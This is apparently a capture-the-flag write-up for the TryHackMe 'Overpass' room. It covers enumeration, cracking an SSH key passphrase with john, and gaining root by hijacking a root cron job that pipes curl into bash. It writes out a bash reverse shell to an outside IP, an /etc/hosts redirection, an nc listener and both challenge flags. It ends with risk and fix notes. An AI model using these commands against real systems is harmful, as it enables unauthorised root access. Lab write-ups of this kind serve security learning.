Overpass - TryHackMe
Enumeration
Nmap:

nmap -sS -n -Pn 10.112.142.157 -sV
22/tcp open ssh  OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
80/tcp open http Golang net/http server
Gobuster:

gobuster dir -u http://10.112.142.157 -w /usr/share/wordlists/dir/common.txt
aboutus/ (301)
admin/ (301)
css/ (301)
downloads/ (301)
img/ (301)
index.html (301)
Web Analysis - /admin
JS login function in the admin page:

async function login() {
  const creds = { username: usernameBox.value, password: passwordBox.value }
  const response = await postData("/api/login", creds)
  const statusOrCookie = await response.text()
  if (statusOrCookie === "Incorrect Credentials") {
    // clear password
  } else {
    Cookies.set("SessionToken", statusOrCookie)
    window.location = "/admin"
  }
}
Login is handled via /api/login and a SessionToken cookie.

Initial Access - SSH Key
Found an encrypted RSA private key in /downloads:

-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC, 8F5D92F34F42626F13A7493AB48F337
...
-----END RSA PRIVATE KEY-----
The key was encrypted, so cracked its passphrase with ssh2john + john:

ssh2john li.txt > ket.txt
john --wordlist=/usr/share/wordlists/rockyou.txt ket.txt
john --show ket.txt
Then used the key + passphrase to login via SSH as james and got user flag:

cat user.txt
thm{65c1aaf000506e56996822c6281e6bf7}
Privilege Escalation - Cron + /etc/hosts Hijack
Cron job as root:

cat /etc/crontab
# Update builds from latest code
* * * * * root curl overpass.thm/downloads/src/buildscript.sh | bash
Hosts file:

127.0.0.1 overpass.thm
Root fetches buildscript.sh every minute from overpass.thm and executes it without verification. overpass.thm resolves to localhost, so it can be redirected to the attacker.

Exploit:

On Kali, create malicious buildscript.sh:
mkdir -p ~/ctf/downloads/src
echo 'sh -i >& /dev/tcp/192.168.154.142/6677 0>&1' > ~/ctf/downloads/src/buildscript.sh
cd ~/ctf
sudo python3 -m http.server 80
On victim, point overpass.thm to attacker IP:
echo "192.168.154.142 overpass.thm" >> /etc/hosts
On Kali, listen:
nc -nvlp 6677
Cron fetched the file every minute:

10.114.164.142 - - [10/Dec/2026 12:58:01] "GET /downloads/src/buildscript.sh HTTP/1.1" 200 -
10.114.164.142 - - [10/Dec/2026 12:59:01] "GET /downloads/src/buildscript.sh HTTP/1.1" 200 -
10.114.164.142 - - [10/Dec/2026 13:00:02] "GET /downloads/src/buildscript.sh HTTP/1.1" 200 -

Root
id
uid=0(root) gid=0(root) groups=0(root)

cat /root/root.txt
thm{7f336f8c359dbac18d54fdd64ea753bb}

Risk
Cron job running curl | bash as root with no integrity check.
Internal hostname overpass.thm can be redirected via /etc/hosts.
Any user who can control the HTTP response or the hosts entry gets root every minute.
Fix: remove curl | bash from cron, use signed scripts, use HTTPS with verification, and restrict write access to /etc/hosts and web root.

